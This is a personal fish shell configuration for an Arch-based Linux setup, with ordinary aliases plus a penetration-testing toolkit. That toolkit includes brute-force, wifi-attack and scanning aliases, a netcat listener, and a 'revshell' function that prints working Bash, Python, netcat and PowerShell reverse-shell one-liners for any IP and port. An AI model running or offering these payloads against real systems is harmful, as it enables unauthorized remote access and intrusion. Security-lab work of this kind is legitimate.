# =============================================================================
# fish config — Thanatos Linux (ported from ~/.zshrc)
# Clean setup + starship, NOT CachyOS's fish base: same reason .zshrc dropped
# cachyos-config.zsh — it brings oh-my-posh/duplicate plugins and its own prompt.
# fish provides natively what zinit added to zsh (autosuggestions, syntax
# highlighting, completions), so there is no plugin section.
# =============================================================================

# ── PATH ─────────────────────────────────────────────────────────────────────
fish_add_path $HOME/.opencode/bin $HOME/.local/bin $HOME/.cargo/bin \
    $HOME/.lmstudio/bin $HOME/go/bin $HOME/.bun/bin \
    /opt/metasploit-framework/bin /opt/ghidra

# ── Environment ──────────────────────────────────────────────────────────────
set -gx EDITOR nvim
set -gx VISUAL nvim
set -gx PAGER less
set -gx LESS -RFX
set -gx MANPAGER 'nvim +Man!'
set -gx XDG_CONFIG_HOME $HOME/.config
set -gx XDG_DATA_HOME $HOME/.local/share
set -gx XDG_CACHE_HOME $HOME/.cache
set -gx XDG_STATE_HOME $HOME/.local/state
set -gx BUN_INSTALL $HOME/.bun
# Wayland
set -gx QT_QPA_PLATFORM wayland
set -gx MOZ_ENABLE_WAYLAND 1
set -gx GDK_BACKEND wayland
set -gx XDG_SESSION_TYPE wayland
set -gx XDG_CURRENT_DESKTOP niri
# FZF
set -gx FZF_DEFAULT_COMMAND 'fd --type f --hidden --follow --exclude .git'
set -gx FZF_DEFAULT_OPTS '--height=50% --layout=reverse --border=rounded --color=bg+:#24283b,bg:#1a1b26,fg:#c0caf5,fg+:#c0caf5 --color=hl:#7aa2f7,hl+:#7dcfff,info:#9ece6a,marker:#f7768e --color=prompt:#7aa2f7,spinner:#bb9af7,pointer:#bb9af7,header:#7aa2f7 --color=border:#3b4261,label:#c0caf5,query:#c0caf5 --pointer= --marker=+'
set -gx FZF_CTRL_T_COMMAND $FZF_DEFAULT_COMMAND
set -gx FZF_ALT_C_COMMAND 'fd --type d --hidden --follow --exclude .git'

# =============================================================================
# Interactive-only below.
# =============================================================================
if status is-interactive
    fish_vi_key_bindings

    # ── Aliases: general ──
    alias v nvim
    alias vi nvim
    alias vim nvim
    alias c clear
    alias q exit
    alias .. 'cd ..'
    alias ... 'cd ../..'
    alias .... 'cd ../../..'
    if command -q eza
        alias ls 'eza --icons --group-directories-first'
        alias ll 'eza -la --icons --group-directories-first --git'
        alias lt 'eza -la --icons --tree --level=2'
        alias la 'eza -a --icons --group-directories-first'
    else
        alias ls 'ls --color=auto'
        alias ll 'ls -la'
        alias la 'ls -a'
    end
    command -q bat; and alias cat 'bat --paging=never'
    alias grep 'command grep --color=auto'
    alias df 'command df -h'
    alias du 'command du -h'
    alias free 'command free -h'

    # ── Aliases: tmux ──
    alias t tmux
    alias ta 'tmux attach -t'
    alias tl 'tmux list-sessions'
    alias tn 'tmux new-session -s'
    alias tk 'tmux kill-session -t'
    alias td 'tmux detach'

    # ── Aliases: git ──
    alias g git
    alias gs 'git status -sb'
    alias ga 'git add'
    alias gc 'git commit'
    alias gp 'git push'
    alias gl 'git log --oneline --graph --decorate -20'
    alias gd 'git diff'
    alias gco 'git checkout'
    alias gb 'git branch'
    alias gpl 'git pull --rebase'
    alias gst 'git stash'

    # ── Aliases: system ──
    alias pac 'sudo pacman'
    alias pacs 'pacman -Ss'
    alias paci 'sudo pacman -S'
    alias pacr 'sudo pacman -Rns'
    alias pacu 'sudo pacman -Syu'
    alias yays 'yay -Ss'
    alias yayi 'yay -S'
    alias yayu 'yay -Syu'
    alias sys systemctl
    alias sysu 'systemctl --user'
    alias jctl 'journalctl -xeu'

    # ── Aliases: LM Studio ──
    alias lmsgui lm-studio
    alias lms-server 'lms server start --port 1234'
    alias lms-stop 'lms server stop'
    alias lms-status 'curl -s http://localhost:1234/v1/models | jq \'.data[].id\' 2>/dev/null; or echo "LM Studio server not running"'

    # ── Aliases: coding ──
    alias py python3
    alias pip pip3
    alias venv 'python3 -m venv .venv'
    alias activate 'source .venv/bin/activate.fish'
    alias cargo-w 'cargo watch -x run'
    alias mk 'make -j'(nproc)
    alias lg lazygit
    alias dc 'docker compose'
    alias dcu 'docker compose up -d'
    alias dcd 'docker compose down'
    alias dcl 'docker compose logs -f'
    alias dps 'docker ps --format "table {{.Names}}\t{{.Status}}\t{{.Ports}}"'

    # ── Aliases: networking / cybersecurity ──
    alias myip 'curl -s ifconfig.me; and echo'
    alias ports 'ss -tulnp'
    alias listening 'ss -tlnp'
    alias connections 'ss -tnp'
    alias pingg 'ping -c 5'
    alias nmap-quick 'nmap -sV -sC -T4'
    alias nmap-full 'nmap -sV -sC -A -T4 -p-'
    alias nmap-udp 'sudo nmap -sU -sV -T4'
    alias nmap-vuln 'nmap --script vuln'
    alias nmap-stealth 'sudo nmap -sS -T2 -f --data-length 24'
    alias nmap-os 'sudo nmap -O -sV'
    alias enum-smb 'enum4linux -a'
    alias enum-dns dnsenum
    alias nikto-scan 'nikto -h'
    alias dirb-scan dirb
    alias gobuster-dir 'gobuster dir -w /usr/share/wordlists/dirb/common.txt -u'
    alias ffuf-dir 'ffuf -w /usr/share/wordlists/dirb/common.txt -u'
    alias ferox 'feroxbuster -w /usr/share/wordlists/dirb/common.txt -u'
    alias msf 'msfconsole -q'
    alias msfv msfvenom
    alias sqlmap-get 'sqlmap --batch --random-agent -u'
    alias hydra-ssh 'hydra -V -f -t 4 ssh://'
    alias john-crack 'john --wordlist=/usr/share/wordlists/rockyou.txt'
    alias hashcat-md5 'hashcat -m 0 -a 0'
    alias airmon 'sudo airmon-ng'
    alias airodump 'sudo airodump-ng'
    alias aireplay 'sudo aireplay-ng'
    alias strings 'command strings -a'
    alias hexdump xxd
    alias objdump-x 'objdump -d -M intel'
    alias strace-f 'strace -f -e trace=network,write'
    alias ltrace-f 'ltrace -f -e "*"'
    alias tcpdump-http 'sudo tcpdump -i any -A -s 0 "tcp port 80 or tcp port 443"'
    alias tcpdump-dns 'sudo tcpdump -i any -n "port 53"'
    alias shark wireshark
    alias tshark-http 'tshark -i any -f "tcp port 80" -Y http'
    alias curl-headers 'curl -sI'
    alias curl-follow 'curl -sL'
    alias whatweb-scan 'whatweb -a 3'
    alias b64e base64
    alias b64d 'base64 -d'
    alias sha256 sha256sum
    alias trivy-image 'trivy image'
    alias trivy-fs 'trivy fs .'
    alias docker-bench 'docker run --rm -it docker/docker-bench-security'
    # BlackArch
    alias harvest 'theHarvester -d'
    alias spiderfoot-web 'spiderfoot -l 127.0.0.1:5001'
    alias sublist3r-enum 'sublist3r -d'
    alias wpscan-enum 'wpscan --enumerate ap,at,u --url'
    alias commix-test 'commix --url'
    alias dalfox-scan 'dalfox url'
    alias jwt-crack jwt_tool
    alias evilwinrm 'evil-winrm -i'
    alias routersploit rsf
    alias wifite-auto 'sudo wifite --kill'
    alias bettercap-sniff 'sudo bettercap -iface'
    alias winpeas-get 'curl -sLO https://github.com/peass-ng/PEASS-ng/releases/latest/download/winPEASany.exe'
    alias pspy32 'curl -sLO https://github.com/DominicBreuker/pspy/releases/latest/download/pspy32'
    alias pspy64 'curl -sLO https://github.com/DominicBreuker/pspy/releases/latest/download/pspy64'
    alias seclist 'ls /usr/share/seclists/'
    alias rockyou 'cat /usr/share/wordlists/rockyou.txt'

    # ── Integrations ──
    command -q starship; and starship init fish | source
    command -q zoxide; and zoxide init fish | source
    command -q direnv; and direnv hook fish | source
    test -f /usr/share/fzf/key-bindings.fish; and source /usr/share/fzf/key-bindings.fish
    test -r /usr/share/doc/pkgfile/command-not-found.fish; and source /usr/share/doc/pkgfile/command-not-found.fish

    # ── Local overrides (per-machine, untracked) ──
    test -r $HOME/.config/fish/local.fish; and source $HOME/.config/fish/local.fish
end

# ── Functions (cybersecurity helpers) ────────────────────────────────────────
function localip -d 'show local IPv4 addresses'
    ip -4 addr show | grep -oP '(?<=inet\s)\d+(\.\d+){3}' | head -5
end

function serve -d 'serve cwd over HTTP (lab exfil/transfer)'
    set -l port $argv[1]; test -z "$port"; and set port 8000
    echo "[*] Serving "(pwd)" on http://0.0.0.0:$port"
    python3 -m http.server $port
end

function listen -d 'reverse-shell listener'
    set -l port $argv[1]; test -z "$port"; and set port 4444
    echo "[*] Listening on port $port ..."
    nc -lvnp $port
end

function revshell -d 'print reverse-shell one-liners: revshell <IP> <PORT>'
    set -l ip $argv[1]; set -l port $argv[2]
    if test -z "$ip" -o -z "$port"
        echo "Usage: revshell <IP> <PORT>"; return 1
    end
    # Payloads are single-quoted (fully literal in fish) with IP/PORT placeholders.
    set -l bash_p 'bash -i >& /dev/tcp/__IP__/__PORT__ 0>&1'
    set -l py_p 'python3 -c \'import socket,subprocess,os;s=socket.socket();s.connect(("__IP__",__PORT__));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])\''
    set -l nc_p 'nc -e /bin/sh __IP__ __PORT__'
    set -l ps_p '$c=New-Object Net.Sockets.TCPClient("__IP__",__PORT__);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length))-ne 0){;$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+"PS "+(pwd).Path+"> ";$sb=([Text.Encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length)}'
    for pair in "Bash:$bash_p" "Python:$py_p" "Netcat:$nc_p" "PowerShell:$ps_p"
        echo "--- "(string split -m1 : $pair)[1]" ---"
        set -l body (string split -m1 : $pair)[2]
        echo (string replace -a __PORT__ $port (string replace -a __IP__ $ip $body))
        echo
    end
end

function pty-upgrade -d 'steps to upgrade a dumb shell to a PTY'
    echo 'python3 -c \'import pty; pty.spawn("/bin/bash")\''
    echo '  then: Ctrl-Z'
    echo '  stty raw -echo; fg'
    echo '  export TERM=xterm-256color'
end

function hashid -d 'guess a hash type by length'
    set -l hash $argv[1]
    test -z "$hash"; and echo "Usage: hashid <hash>"; and return 1
    switch (string length -- $hash)
        case 32; echo "Likely: MD5 / NTLM"
        case 40; echo "Likely: SHA-1"
        case 56; echo "Likely: SHA-224"
        case 64; echo "Likely: SHA-256"
        case 96; echo "Likely: SHA-384"
        case 128; echo "Likely: SHA-512"
        case '*'; echo "Unknown hash length: "(string length -- $hash)" chars"
    end
end

function extract -d 'extract any archive'
    set -l f $argv[1]
    if not test -f "$f"
        echo "'$f' is not a valid file"; return 1
    end
    switch $f
        case '*.tar.bz2'; tar xjf $f
        case '*.tar.gz'; tar xzf $f
        case '*.tar.xz'; tar xJf $f
        case '*.bz2'; bunzip2 $f
        case '*.rar'; unrar x $f
        case '*.gz'; gunzip $f
        case '*.tar'; tar xf $f
        case '*.tbz2'; tar xjf $f
        case '*.tgz'; tar xzf $f
        case '*.zip'; unzip $f
        case '*.Z'; uncompress $f
        case '*.7z'; 7z x $f
        case '*'; echo "Cannot extract '$f'"
    end
end

function quickscan -d 'quick host discovery: quickscan <target/CIDR>'
    set -l target $argv[1]
    test -z "$target"; and echo "Usage: quickscan <target/CIDR>"; and return 1
    echo "[*] Quick TCP scan on $target"
    nmap -sn $target | grep "Nmap scan report" | awk '{print $NF}'
end

function recon -d 'whois + DNS summary: recon <domain>'
    set -l domain $argv[1]
    test -z "$domain"; and echo "Usage: recon <domain>"; and return 1
    echo "=== WHOIS ==="
    whois $domain | grep -iE "registrant|admin|name server|creation|expir" | head -15
    echo; echo "=== DNS A Records ==="; dig +short $domain A
    echo; echo "=== DNS MX Records ==="; dig +short $domain MX
    echo; echo "=== DNS TXT Records ==="; dig +short $domain TXT
end

# ── Greeting ─────────────────────────────────────────────────────────────────
function fish_greeting
    command -q fastfetch; and fastfetch
end
